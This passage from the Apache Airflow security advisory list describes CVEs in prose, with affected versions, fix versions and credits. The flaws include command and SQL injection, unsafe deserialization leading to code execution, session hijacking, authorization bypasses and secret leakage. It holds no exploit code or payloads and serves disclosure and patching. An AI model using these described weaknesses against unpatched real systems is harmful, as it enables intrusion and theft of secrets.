* https://lists.apache.org/thread/1rs2v7fcko2otl6n9ytthcj87cmsgx51


### Credits
* Kai Aizen (finder)
* Aritra Basu (remediation developer)


## Bad example of BashOperator shell injection via dag_run.conf ## { #CVE-2026-30898 }

CVE-2026-30898 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-30898) [\[CVE json\]](./CVE-2026-30898.cve.json) [\[OSV json\]](./CVE-2026-30898.osv.json)



_Last updated: 2026-11-03T06:20:35.826Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.0


### Description

An example of BashOperator in Airflow documentation suggested a way of passing dag_run.conf in the way that could cause unsanitized user input to be used to escalate privileges of UI user to allow execute code on worker. Users should review if any of their own DAGs have adopted this incorrect advice.<br>

### References
* https://github.com/apache/airflow/pull/64129
* https://lists.apache.org/thread/26zmhfj1t95c1hld2r14ho81nzh1bdc8


### Credits
* Peyton Kennedy (p80n-sec) from Endor Labs (finder)
* Kevin Yang (remediation developer)


## Path of session token in cookie does not consider base_url - session hijacking via co-hosted applications ## { #CVE-2026-28779 }

CVE-2026-28779 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-28779) [\[CVE json\]](./CVE-2026-28779.cve.json) [\[OSV json\]](./CVE-2026-28779.osv.json)



_Last updated: 2026-11-03T06:20:34.656Z_

### Affected

* Apache Airflow from 3.0.0 before 3.1.8


### Description

Apache Airflow versions 3.1.0 through 3.1.7&nbsp;<span style="background-color: rgb(255, 255, 255);">session token (_token) in cookies is set to path=/ regardless of the configured [webserver] base_url or [api] base_url.<br><p>This allows any application co-hosted under the same domain to capture valid Airflow session tokens from HTTP request headers, allowing full session takeover without attacking Airflow itself.</p></span>Users are recommended to upgrade to Apache Airflow 3.1.8 or later, which resolves this issue.<br>

### References
* https://github.com/apache/airflow/pull/62771
* https://lists.apache.org/thread/r4n5znb8mcq14wo9v8ndml36nxlksdqb


### Credits
* Daniel Wolf (finder)
* Daniel Wolf (remediation developer)


## DAG authorization bypass ## { #CVE-2026-28563 }

CVE-2026-28563 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-28563) [\[CVE json\]](./CVE-2026-28563.cve.json) [\[OSV json\]](./CVE-2026-28563.osv.json)



_Last updated: 2026-11-03T06:20:33.514Z_

### Affected

* Apache Airflow from 3.0.0 before 3.1.8


### Description

Apache Airflow versions 3.1.0 through 3.1.7 /ui/dependencies endpoint returns the full DAG dependency graph without filtering by authorized DAG IDs. This allows an authenticated user with only DAG Dependencies permission to enumerate DAGs they are not authorized to view.<br><br><br>Users are recommended to upgrade to Apache Airflow 3.1.8 or later, which resolves this issue.<br><br><br>

### References
* https://github.com/apache/airflow/pull/62046
* https://lists.apache.org/thread/dwzf62qg9z8wvfsjknpfd8bvtwghd49s


### Credits
* Masamune - Unit515 OPSWAT (finder)
* Shubham Raj (remediation developer)


## JWT Token Exposure in KubernetesExecutor Command-Line Arguments ## { #CVE-2026-27173 }

CVE-2026-27173 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-27173) [\[CVE json\]](./CVE-2026-27173.cve.json) [\[OSV json\]](./CVE-2026-27173.osv.json)



_Last updated: 2026-05-22T18:42:19.144Z_

### Affected

* Apache Airflow CNCF Kubernetes provider before 10.17.0


### Description

JWT tokens that were used by workers in Kubernetes Executors have been exposed to users who had read only access to Kuberentes Pods. This could allow users with just read-only access to perform actions that were only available to running tasks via Task SDK and potentially allow to modify state of Airflow Database for tasks.

### References
* https://github.com/apache/airflow/pull/60108
* https://lists.apache.org/thread/pk3m2z4s2rkmc0v6gh9hnch9spc6stqw


### Credits
* Nikolai Dvoinishnikov, Welltory (finder)
* Anton Kuznetsov, Welltory (finder)
* Anish Giri (remediation developer)


## Wildcard DagVersion Listing Bypasses Per‑DAG RBAC and Leaks Metadata ## { #CVE-2026-26929 }

CVE-2026-26929 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-26929) [\[CVE json\]](./CVE-2026-26929.cve.json) [\[OSV json\]](./CVE-2026-26929.osv.json)



_Last updated: 2026-11-03T06:20:32.358Z_

### Affected

* Apache Airflow from 3.0.0 before 3.1.8


### Description

Apache Airflow versions 3.0.0 through 3.1.7<span style="background-color: rgb(255, 255, 255);">&nbsp;FastAPI DagVersion listing API does not apply per-DAG authorization filtering when the request is made with dag_id set to "~" (wildcard for all DAGs). As a result, version metadata of DAGs that the requester is not authorized to access is returned.</span><br><br><br>Users are recommended to upgrade to Apache Airflow 3.1.8 or later, which resolves this issue.<br><br><br>

### References
* https://github.com/apache/airflow/pull/61675
* https://lists.apache.org/thread/g5o6khx83jwqvdyn0mlyb0krt35cs9ss


### Credits
* Pierre Jeambrun (remediation developer)


## API extra-links triggers XCom deserialization/class instantiation (Airflow 3.1.5) ## { #CVE-2026-25917 }

CVE-2026-25917 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-25917) [\[CVE json\]](./CVE-2026-25917.cve.json) [\[OSV json\]](./CVE-2026-25917.osv.json)



_Last updated: 2026-11-03T06:20:31.228Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.0


### Description

Dag Authors, who normally should not be able to execute code in the webserver context could craft XCom payload causing the webserver to execute arbitrary code. Since Dag Authors are already highly trusted, severity of this issue is Low.<br><br>Users are recommended to upgrade to Apache Airflow 3.2.0, which fixes the issue.<br>

### References
* https://github.com/apache/airflow/pull/61641
* https://lists.apache.org/thread/6whgpkqbh12rvpfmvcg8b0vwlv4hq3po


### Credits
* Mahammad Huseynkhanli (finder)
* Amogh Desai (remediation developer)


## Apache Airflow AWS Auth Manager - Host Header Injection Leading to SAML Authentication Bypass ## { #CVE-2026-25604 }

CVE-2026-25604 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-25604) [\[CVE json\]](./CVE-2026-25604.cve.json) [\[OSV json\]](./CVE-2026-25604.osv.json)



_Last updated: 2026-03-09T10:39:37.628Z_

### Affected

* Apache Airflow Providers Amazon from 8.0.0 before 9.22.0


### Description

<p>In AWS Auth manager, the origin of the SAML authentication has been used as provided by the client and not verified against the actual instance URL.&nbsp;<br>This allowed to gain access to different instances with potentially different access controls by reusing SAML response from other instances.</p>You should upgrade to 9.22.0 version of provider if you use AWS Auth Manager.<br><br>

### References
* https://github.com/apache/airflow/pull/61368
* https://lists.apache.org/thread/spwwrsmwxod7fpttcd7n7zs46j839l77


### Credits
* Sungwuk Jung (finder)


## Sensitive Azure Service Bus connection string (and possibly other providers) exposed to users with view access ## { #CVE-2026-25219 }

CVE-2026-25219 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-25219) [\[CVE json\]](./CVE-2026-25219.cve.json) [\[OSV json\]](./CVE-2026-25219.osv.json)



_Last updated: 2026-11-03T06:20:30.072Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.1.8


### Description

The `access_key` and `connection_string` connection properties were not marked as sensitive names in secrets masker. This means that user with read permission could see the values in Connection UI, as well as when Connection was accidentaly logged to logs, those values could be seen in the logs. Azure Service Bus used those properties to store sensitive values. Possibly other providers could be also affected if they used the same fields to store sensitive data.<br><br>If you used Azure Service Bus connection with those values set or if you have other connections with those values storing sensitve values, you should upgrade Airflow to 3.1.8

### References
* https://github.com/apache/airflow/pull/61580
* https://github.com/apache/airflow/pull/61582
* https://lists.apache.org/thread/t4dlmqkn0njz4chk3g7mdgzb96y4ttqh


### Credits
* Saurabh Banawar (finder)


## Assigning single DAG permission leaked all DAGs Import Errors ## { #CVE-2026-24098 }

CVE-2026-24098 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-24098) [\[CVE json\]](./CVE-2026-24098.cve.json) [\[OSV json\]](./CVE-2026-24098.osv.json)



_Last updated: 2026-11-03T06:20:28.903Z_

### Affected

* Apache Airflow from 3.0.0 before 3.1.7


### Description

Apache Airflow versions 3.0.0 - 3.1.7, has vulnerability that allows authenticated UI users with permission to one or more specific Dags to view import errors generated by other Dags they did not have access to. <br><br>Users are advised to upgrade to 3.1.7 or later, which resolves this issue

### References
* https://github.com/apache/airflow/pull/60801
* https://lists.apache.org/thread/nx96435v77xdst7ls5lk57kqvqyj095x


### Credits
* Saurabh (finder)


## Airflow externalLogUrl Permission Bypass ## { #CVE-2026-22922 }

CVE-2026-22922 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-22922) [\[CVE json\]](./CVE-2026-22922.cve.json) [\[OSV json\]](./CVE-2026-22922.osv.json)



_Last updated: 2026-11-03T06:20:27.721Z_

### Affected

* Apache Airflow from 3.1.0 before 3.1.7


### Description

Apache Airflow versions 3.1.0 through 3.1.6 contain an authorization flaw that can allow an authenticated user with custom permissions limited to task access to view task logs without having task log access. <br><br>Users are recommended to upgrade to Apache Airflow 3.1.7 or later, which resolves this issue.<br>

### References
* https://github.com/apache/airflow/pull/60412
* https://lists.apache.org/thread/gdb7vffhpmrj5hp1j0oj1j13o4vmsq40


### Credits
* 34selen (finder)
* Shubham Raj (remediation developer)


## Unsafe Pickle Deserialization in apache-airflow-providers-http leading to RCE via HttpOperator ## { #CVE-2025-69219 }

CVE-2025-69219 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-69219) [\[CVE json\]](./CVE-2025-69219.cve.json) [\[OSV json\]](./CVE-2025-69219.osv.json)



_Last updated: 2026-03-09T10:19:56.479Z_

### Affected

* Apache Airflow Providers Http from 5.1.0 before 6.0.0


### Description

<p>A user with access to the DB could craft a database entry that would result in executing code on Triggerer - which gives anyone who have access to DB the same permissions as Dag Author. Since direct DB access is not usual and recommended for Airflow, the likelihood of it making any damage is low.<br><br>You should upgrade to version 6.0.0 of the provider to avoid even that risk.</p>

### References
* https://github.com/apache/airflow/pull/61662
* https://lists.apache.org/thread/zjkfb2njklro68tqzym092r4w65m5dq0


### Credits
* skypher (finder)
* Shauryae1337 (GitHub: https://github.com/Shauryae1337) (finder)
* Ahmet Artuç (finder)


## proxy credentials for various providers might leak in task logs ## { #CVE-2025-68675 }

CVE-2025-68675 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-68675) [\[CVE json\]](./CVE-2025-68675.cve.json) [\[OSV json\]](./CVE-2025-68675.osv.json)



_Last updated: 2026-11-03T06:20:26.542Z_

### Affected

* Apache Airflow before 2.11.1
* Apache Airflow from 3.0.0 before 3.1.6


### Description

In Apache Airflow versions before 3.1.6, and 2.11.1 the proxies and proxy fields within a Connection may include proxy URLs containing embedded authentication information. These fields were not treated as sensitive by default and therefore were not automatically masked in log output. As a result, when such connections are rendered or printed to logs, proxy credentials embedded in these fields could be exposed.<br><br>Users are recommended to upgrade to 3.1.6 or later for Airflow 3, and 2.11.1 or later for Airflow 2 which fixes this issue

### References
* https://lists.apache.org/thread/x6kply4nqd4vc4wgxtm6g9r2tt63s8c5
* https://github.com/apache/airflow/pull/59688


### Credits
* lwlkr https://github.com/kwkr (finder)
* Ankit Chaurasia (remediation developer)


## Secrets in rendered templates could contain parts of sensitive values when truncated ## { #CVE-2025-68438 }

CVE-2025-68438 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-68438) [\[CVE json\]](./CVE-2025-68438.cve.json) [\[OSV json\]](./CVE-2025-68438.osv.json)



_Last updated: 2026-11-03T06:20:25.358Z_

### Affected

* Apache Airflow from 3.1.0 before 3.1.6


### Description

In Apache Airflow versions before 3.1.6, when rendered template fields in a Dag exceed [core]&nbsp;<code>max_templated_field_length</code>, sensitive values could be exposed in cleartext in the Rendered Templates UI. This occurred because serialization of those fields used a secrets masker instance that did not include user-registered <code>mask_secret()</code> patterns, so secrets were not reliably masked before truncation and display.<br><br>Users are recommended to upgrade to 3.1.6 or later, which fixes this issue<br>

### References
* https://lists.apache.org/thread/55n7b4nlsz3vo5n4h5lrj9bfsk8ctyff


### Credits
* William Ashe (finder)
* Amogh Desai (remediation developer)


## Edge3 Worker RPC RCE on Airflow 2 ## { #CVE-2025-67895 }

CVE-2025-67895 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-67895) [\[CVE json\]](./CVE-2025-67895.cve.json) [\[OSV json\]](./CVE-2025-67895.osv.json)



_Last updated: 2025-12-17T11:48:30.034Z_

### Affected

* Apache Airflow Providers Edge3 before 2.0.0


### Description

<p>Edge3 Worker RPC RCE on Airflow 2.</p><p>This issue affects Apache Airflow Providers Edge3: before 2.0.0 - and only if you installed and configured it on Airflow 2.</p><p></p><p>The Edge3 provider support in Airflow 2 has been always development-only and not officially released, however if you installed and configured Edge3 provider in Airflow 2, it implicitly enabled non-public (normally) API which was used to test Edge Provider in Airflow 2 during the development. This API allowed Dag author to perform Remote Code Execution in the webserver context, which Dag Author was not supposed to be able to do.</p><p>If you installed and configured Edge3 provider for Airflow 2, you should uninstall it and migrate to Airflow 3. The new Edge3 provider versions (&gt;=2.0.0) has minimum version of Airflow set to 3 and the RCE-prone Airflow 2 code is removed, so it should no longer be possible to use the Edge3 provider 2.0.0+ on Airflow 2.</p><p>If you used Edge Provider in Airflow 3, you are not affected.</p><p></p>

### References
* https://github.com/apache/airflow/pull/59143
* https://lists.apache.org/thread/hhnmmzkj5qx5gbk6pdkh8tcsx5oj1nqs


### Credits
* Lee (finder)


## Secrets in rendered templates not redacted properly and exposed in the UI ## { #CVE-2025-66388 }

CVE-2025-66388 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-66388) [\[CVE json\]](./CVE-2025-66388.cve.json) [\[OSV json\]](./CVE-2025-66388.osv.json)



_Last updated: 2026-11-03T06:20:24.188Z_

### Affected

* Apache Airflow from 3.1.0 before 3.1.4


### Description

A vulnerability in Apache Airflow allowed authenticated UI users to view secret values in rendered templates due to secrets not being properly redacted,&nbsp;potentially exposing secrets to users without the appropriate authorization.<br><br>Users are recommended to upgrade to version 3.1.4, which fixes this issue.

### References
* https://github.com/apache/airflow/pull/58772
* https://lists.apache.org/thread/mv9hzsx8grjf7gdlkxwppnpbtogtls2g


### Credits
* William Ashe (finder)
* Amogh Desai (remediation developer)


## Secrets from Airflow config file logged in plain text in DAG run logs UI ## { #CVE-2025-66236 }

CVE-2025-66236 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-66236) [\[CVE json\]](./CVE-2025-66236.cve.json) [\[OSV json\]](./CVE-2025-66236.osv.json)



_Last updated: 2026-11-03T06:20:23.049Z_

### Affected

* Apache Airflow from 3.0.0 before 3.2.0


### Description

<p>Before Airflow 3.2.0, it was unclear that secure Airflow deployments require the Deployment Manager to take appropriate actions and pay attention to security details and security model of Airflow. Some assumptions the Deployment Manager could make were not clear or explicit enough, even though Airflow's intentions and security model of Airflow did not suggest different assumptions. The overall security model [1], workload isolation [2], and JWT authentication details [3] are now described in more detail. Users concerned with role isolation and following the Airflow security model of Airflow are advised to upgrade to Airflow 3.2, where several security improvements have been implemented. They should also read and follow the relevant documents to make sure that their deployment is secure enough. It also clarifies that the Deployment Manager is ultimately responsible for securing your Airflow deployment. This had also been communicated via Airflow 3.2.0 Blog announcement [4].</p><blockquote><p>[1] Security Model: <a target="_blank" rel="nofollow" href="https://airflow.apache.org/docs/apache-airflow/stable/security/jwt_token_authentication.html">https://airflow.apache.org/docs/apache-airflow/stable/security/jwt_token_authentication.html</a><br>[2] Workload isolation: <a target="_blank" rel="nofollow" href="https://airflow.apache.org/docs/apache-airflow/stable/security/workload.html">https://airflow.apache.org/docs/apache-airflow/stable/security/workload.html</a><br>[3] JWT Token authentication: <a target="_blank" rel="nofollow" href="https://airflow.apache.org/docs/apache-airflow/stable/security/jwt_token_authentication.html">https://airflow.apache.org/docs/apache-airflow/stable/security/jwt_token_authentication.html</a><br>[4] Airflow 3.2.0 Blog announcement: <a target="_blank" rel="nofollow" href="https://airflow.apache.org/blog/airflow-3.2.0/">https://airflow.apache.org/blog/airflow-3.2.0/</a></p></blockquote><br><br>Users are recommended to upgrade to version 3.2.0, which fixes this issue.

### References
* https://github.com/apache/airflow/pull/58662
* https://lists.apache.org/thread/g8fyy1tkmxkkfk7tx2v6h8mvwzpyykbo


### Credits
* Saurabh Banawar (finder)
* Amogh Desai (remediation developer)


## Disclosure of secrets to UI via kwargs ## { #CVE-2025-65995 }

CVE-2025-65995 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-65995) [\[CVE json\]](./CVE-2025-65995.cve.json) [\[OSV json\]](./CVE-2025-65995.osv.json)



_Last updated: 2026-11-03T06:20:21.899Z_

### Affected

* Apache Airflow before 2.11.1
* Apache Airflow from 3.0.0 before 3.1.4


### Description

When a DAG failed during parsing, Airflow’s error-reporting in the UI could include the full kwargs passed to the operators. If those kwargs contained sensitive values (such as secrets), they might be exposed in the UI tracebacks to authenticated users who had permission to view that DAG.&nbsp;<br><br>The issue has been fixed in Airflow 3.1.4 and 2.11.1, and users are strongly advised to upgrade to prevent potential disclosure of sensitive information.

### References
* https://github.com/apache/airflow/pull/58252
* https://lists.apache.org/thread/1qzlrjo2wmlzs0rrgzgslj2pzkor0dr2
* https://github.com/apache/airflow/pull/61883


### Credits
* Frieder Gottman (Cariad) (finder)
* Jens Scheffler (Bosch) (reporter)
* Jens Scheffler (Bosch) (remediation developer)


## Privilege boundary bypass in bulk APIs (create action can upsert existing Pools/Connections/Variables) ## { #CVE-2025-62503 }

CVE-2025-62503 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-62503) [\[CVE json\]](./CVE-2025-62503.cve.json) [\[OSV json\]](./CVE-2025-62503.osv.json)



_Last updated: 2025-10-30T09:11:15.486Z_

### Affected

* Apache Airflow from 3.0.0 before 3.1.1


### Description

User with CREATE and no UPDATE privilege for Pools, Connections, Variables could update existing records via bulk create API with overwrite action.<br><br><br>

### References
* https://lists.apache.org/thread/3v58249qscyn1hg240gh8hqg9pb4okcr


### Credits
* Maciej Kawka (finder)


## Airflow 3 API: /api/v2/dagReports executes DAG Python in API ## { #CVE-2025-62402 }

CVE-2025-62402 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-62402) [\[CVE json\]](./CVE-2025-62402.cve.json) [\[OSV json\]](./CVE-2025-62402.osv.json)



_Last updated: 2026-11-03T06:20:20.762Z_

### Affected

* Apache Airflow from 3.0.0 before 3.1.1


### Description

API users via `/api/v2/dagReports` could perform Dag code execution in the context of the api-server if the api-server was deployed in the environment where Dag files were available.<br>

### References
* https://lists.apache.org/thread/vbzxnxn031wb998hsd7vqnvh4z8nx6rs


### Credits
* kwkr (https://github.com/kwkr) (reporter)


## Airflow Logout Not Invalidating JWT ## { #CVE-2025-57735 }

CVE-2025-57735 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-57735) [\[CVE json\]](./CVE-2025-57735.cve.json) [\[OSV json\]](./CVE-2025-57735.osv.json)



_Last updated: 2026-11-03T06:20:19.587Z_

### Affected

* Apache Airflow from 3.0.0 before 3.2.0


### Description

<p>When user logged out, the JWT token the user had authtenticated with was not invalidated, which could lead to reuse of that token in case it was intercepted. In Airflow 3.2 we implemented the mechanism that implements token invalidation at logout. Users who are concerned about the logout scenario and possibility of intercepting the tokens, should upgrade to Airflow 3.2+</p><br><br>Users are recommended to upgrade to version 3.2.0, which fixes this issue.

### References
* https://github.com/apache/airflow/pull/61339
* https://github.com/apache/airflow/pull/56633
* https://lists.apache.org/thread/ovn8mpd8zkc604hojt7x3wsw3kc60x98


### Credits
* Saurabh Banawar (finder)
* Anish Giri (remediation developer)
* vincent beck (remediation developer)


## Command injection in "example_dag_decorator" ## { #CVE-2025-54941 }

CVE-2025-54941 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-54941) [\[CVE json\]](./CVE-2025-54941.cve.json) [\[OSV json\]](./CVE-2025-54941.osv.json)



_Last updated: 2026-11-03T06:20:18.451Z_

### Affected

* Apache Airflow from 3.0.0 before 3.0.5


### Description

An example dag `example_dag_decorator` had non-validated parameter that allowed the UI user to redirect the example to a malicious server and execute code on worker. This however required that the example dags are enabled in production (not default) or the example dag code copied to build your own similar dag. If you used the `example_dag_decorator` please review it and apply the changes implemented in Airflow 3.0.5 accordingly.<br><br><br>

### References
* https://lists.apache.org/thread/c6q6nofc6xl5bms039ks9b34v0v36df1


### Credits
* Nacl (reporter)


## Connection sensitive details exposed to users with READ permissions ## { #CVE-2025-54831 }

CVE-2025-54831 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-54831) [\[CVE json\]](./CVE-2025-54831.cve.json) [\[OSV json\]](./CVE-2025-54831.osv.json)



_Last updated: 2026-11-03T06:20:17.333Z_

### Affected

* Apache Airflow at 3.0.3


### Description

<p></p><p>Apache Airflow 3 introduced a change to the handling of sensitive information in Connections. The intent was to restrict access to sensitive connection fields to <em>Connection Editing Users</em>, effectively applying a "write-only" model for sensitive values.</p>
<p>In Airflow 3.0.3, this model was unintentionally violated: sensitive connection information could be viewed by users with READ permissions through both the API and the UI. This behavior also bypassed the `<code>AIRFLOW__CORE__HIDE_SENSITIVE_VAR_CONN_FIELDS`</code> configuration option.</p>
<p>This issue does not affect Airflow 2.x, where exposing sensitive information to connection editors was the intended and documented behavior.</p><p></p><p><br></p><p>Users of Airflow 3.0.3 are advised to upgrade Airflow to &gt;=3.0.4.</p>

### References
* https://lists.apache.org/thread/vblmfqtydrp5zgn2q8tj3slk5podxspf


## RCE by race condition in example_xcom dag ## { #CVE-2025-54550 }

CVE-2025-54550 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-54550) [\[CVE json\]](./CVE-2025-54550.cve.json) [\[OSV json\]](./CVE-2025-54550.osv.json)



_Last updated: 2026-11-03T06:20:16.158Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.0


### Description

<p>The example <code>example_xcom</code>&nbsp;that was included in airflow documentation implemented unsafe pattern of reading value<br>from xcom in the way that could be exploited to allow UI user who had access to modify XComs to perform arbitrary<br>execution of code on the worker. Since the UI users are already highly trusted, this is a Low severity vulnerability.</p><p>It does not affect Airflow release - example_dags are not supposed to be enabled in production environment, however<br>users following the example could replicate the bad pattern. Documentation of Airflow 3.2.0 contains version of<br>the example with improved resiliance for that case.</p>Users who followed that pattern are advised to adjust their implementations accordingly.<br><br>

### References
* https://lists.apache.org/thread/3mf4cfx070ofsnf9qy0s2v5gqb5sc2g1
* https://github.com/apache/airflow/pull/63200


### Credits
* Vincent55 Yang (finder)


## Potential SQL injection in CopyFromExternalStageToSnowflakeOperator ## { #CVE-2025-50213 }

CVE-2025-50213 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-50213) [\[CVE json\]](./CVE-2025-50213.cve.json) [\[OSV json\]](./CVE-2025-50213.osv.json)



_Last updated: 2025-06-24T07:06:50.934Z_

### Affected

* Apache Airflow Providers Snowflake before 6.4.0


### Description

<p>Failure to Sanitize Special Elements into a Different Plane (Special Element Injection) vulnerability in Apache Airflow Providers Snowflake.</p><p>This issue affects Apache Airflow Providers Snowflake: before 6.4.0.</p><span style="background-color: rgb(255, 255, 255);"><span style="background-color: rgb(255, 255, 255);">Sanitation of table and stage parameters were added in</span>&nbsp;CopyFromExternalStageToSnowflakeOperator&nbsp;<span style="background-color: rgb(255, 255, 255);">to prevent</span><span style="background-color: rgb(255, 255, 255);">&nbsp;SQL injection</span></span><br><p>Users are recommended to upgrade to version 6.4.0, which fixes the issue.</p>

### References
* https://github.com/apache/airflow/pull/51734
* https://lists.apache.org/thread/2kqfmyt2pghg5f6797g8hzvq331v8qx3


### Credits
* Nhien Pham (@nhienit) at Galaxy One (finder)


## Remote Code Execution via Sql Injection ## { #CVE-2025-30473 }

CVE-2025-30473 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-30473) [\[CVE json\]](./CVE-2025-30473.cve.json) [\[OSV json\]](./CVE-2025-30473.osv.json)



_Last updated: 2025-04-07T08:31:55.441Z_

### Affected

* Apache Airflow Common SQL Provider before 1.24.1


### Description

<p>Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection') vulnerability in Apache Airflow Common SQL Provider.<br><br><span style="background-color: rgb(255, 255, 255);">When using the partition clause in SQLTableCheckOperator as parameter (which was a recommended pattern), Authenticated UI User could inject arbitrary SQL command when triggering DAG exposing partition_clause to the user.<br></span><span style="background-color: rgb(255, 255, 255);">This allowed the DAG Triggering user to escalate privileges to execute those arbitrary commands which they normally would not have.</span><br></p><p>This issue affects Apache Airflow Common SQL Provider: before 1.24.1.</p><p>Users are recommended to upgrade to version 1.24.1, which fixes the issue.</p>

### References
* https://github.com/apache/airflow/pull/48098
* https://lists.apache.org/thread/53klkv790cylqcop0350w7nfq1y6h0t2


### Credits
* nxczje (reporter)


## Connection Secrets not masked in UI when Connection are added via Airflow cli ## { #CVE-2025-27555 }

CVE-2025-27555 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-27555) [\[CVE json\]](./CVE-2025-27555.cve.json) [\[OSV json\]](./CVE-2025-27555.osv.json)



_Last updated: 2026-03-11T15:10:00.713Z_

### Affected

* Apache Airflow before 2.11.1


### Description

Airflow versions before 2.11.1 have a vulnerability that allows authenticated users with audit log access to see sensitive values in audit logs which they should not see. When sensitive connection parameters were set via airflow CLI, values of those variables appeared in the audit log and were stored unencrypted in the Airflow database. While this risk is limited to users with audit log access, it is recommended to upgrade to Airflow 2.11.1 or a later version, which addresses this issue. Users who previously used the CLI to set connections should manually delete entries with those connection sensitive values from the log table. This is similar but not the same issue as CVE-2024-50378

### References
* https://github.com/apache/airflow/pull/61882
* https://lists.apache.org/thread/nxovkp319jo8vg498gql1yswtb2frbkw


### Credits
* sw0rd1ight (finder)


## SQL injection in MySQL provider core function ## { #CVE-2025-27018 }

CVE-2025-27018 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2025-27018) [\[CVE json\]](./CVE-2025-27018.cve.json) [\[OSV json\]](./CVE-2025-27018.osv.json)



_Last updated: 2025-03-19T09:06:05.242Z_

### Affected

* Apache Airflow MySQL Provider before 6.2.0


### Description

<p>Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection') vulnerability in Apache Airflow MySQL Provider.</p><span style="background-color: rgb(255, 255, 255);">When user triggered a DAG with dump_sql or load_sql functions they could pass a table parameter from a UI, that could cause SQL injection by running SQL that was not intended.<br>It could lead to data corruption, modification and others.</span><br><p>This issue affects Apache Airflow MySQL Provider: before 6.2.0.</p><p>Users are recommended to upgrade to version 6.2.0, which fixes the issue.</p>

### References
* https://github.com/apache/airflow/pull/47254
* https://github.com/apache/airflow/pull/47255
* https://lists.apache.org/thread/m8ohgkwz4mq9njohf66sjwqjdy28gvzf


### Credits
* Vincent55 (DEVCORE Internship Program) (finder)


## SSTI to Code Execution in Airflow through Shared DB Information ## { #CVE-2024-56373 }

CVE-2024-56373 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-56373) [\[CVE json\]](./CVE-2024-56373.cve.json) [\[OSV json\]](./CVE-2024-56373.osv.json)



_Last updated: 2026-02-24T10:06:39.270Z_

### Affected

* Apache Airflow before 2.11.1


### Description

<p>DAG Author (who already has quite a lot of permissions) could manipulate database of Airflow 2 in the way to execute arbitrary code in the web-server context, which they should normally not be able to do, leading to potentially remote code execution in the context of web-server (server-side) as a result of a user viewing historical task information.</p>The functionality responsible for that (log template history) has been disabled by default in 2.11.1 and users should upgrade to Airflow 3 if they want to continue to use log template history. They can also manually modify historical log file names if they want to see historical logs that were generated before the last log template change.

### References
* https://github.com/apache/airflow/pull/61880
* https://lists.apache.org/thread/2vrmrhcht6g7cp5yjxpnrk2wtrncm6cy


### Credits
* Seokchan Yoon. (finder)


## Secrets not masked in UI when sensitive variables are set via Airflow cli ## { #CVE-2024-50378 }

CVE-2024-50378 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-50378) [\[CVE json\]](./CVE-2024-50378.cve.json) [\[OSV json\]](./CVE-2024-50378.osv.json)



_Last updated: 2024-11-08T14:37:07.862Z_

### Affected

* Apache Airflow before 2.10.3


### Description

Airflow versions before 2.10.3 have a vulnerability that allows authenticated users with audit log access to see sensitive values in audit logs which they should not see.&nbsp;When sensitive variables were set via airflow CLI, values of those variables appeared in the audit log and were stored unencrypted in the Airflow database. While this risk is limited to users with audit log access, it is recommended to upgrade to Airflow 2.10.3 or a later version, which addresses this issue. Users who previously used the CLI to set secret variables should manually delete entries with those variables from the log table.

### References
* https://github.com/apache/airflow/pull/43123
* https://lists.apache.org/thread/17rxys384lzfd6nhm3fztzgvk47zy7jb


### Credits
* Saurabh Banawar (finder)
* Shubham Raj (remediation developer)


## Sensitive configuration values are not masked in the logs by default ## { #CVE-2024-45784 }

CVE-2024-45784 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-45784) [\[CVE json\]](./CVE-2024-45784.cve.json) [\[OSV json\]](./CVE-2024-45784.osv.json)



_Last updated: 2024-11-15T08:20:02.608Z_

### Affected

* Apache Airflow before 2.10.3


### Description

Apache Airflow versions before 2.10.3 contain a vulnerability that could expose sensitive configuration variables in task logs. This vulnerability allows DAG authors to unintentionally or intentionally log sensitive configuration variables. Unauthorized users could access these logs, potentially exposing critical data that could be exploited to compromise the security of the Airflow deployment. In version 2.10.3, secrets are now masked in task logs to prevent sensitive configuration variables from being exposed in the logging output. Users should upgrade to Airflow 2.10.3 or the latest version to eliminate this vulnerability.&nbsp;If you suspect that DAG authors could have logged the secret values to the logs and that your logs are not additionally protected, it is also recommended that you update those secrets.

### References
* https://github.com/apache/airflow/pull/43040
* https://lists.apache.org/thread/k2jm55jztlbmk4zrlh10syvq3n57hl4h


### Credits
* Saurabh Banawar (finder)
* Amogh Desai (remediation developer)


## Command Injection in an example DAG ## { #CVE-2024-45498 }

CVE-2024-45498 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2024-45498) [\[CVE json\]](./CVE-2024-45498.cve.json) [\[OSV json\]](./CVE-2024-45498.osv.json)



